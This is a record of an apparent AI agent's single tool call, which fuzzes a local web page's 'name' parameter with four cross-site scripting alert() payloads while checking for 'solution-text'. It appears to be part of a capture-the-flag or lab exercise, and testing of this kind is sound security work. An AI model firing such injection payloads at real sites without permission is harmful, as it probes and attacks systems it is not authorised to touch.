# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"keyword":"solution-text","max-requests":4,"url":"http://127.0.0.1:32810/page?name={{urlescape({{params(payload)}})}}","variables":{"payload":["alert('a','XSS')","alert('a');alert('XSS')","alert(1,'XSS')","alert(('a'),'XSS')"]}},"identifier":"xss_quote_pair_survivor"}
```

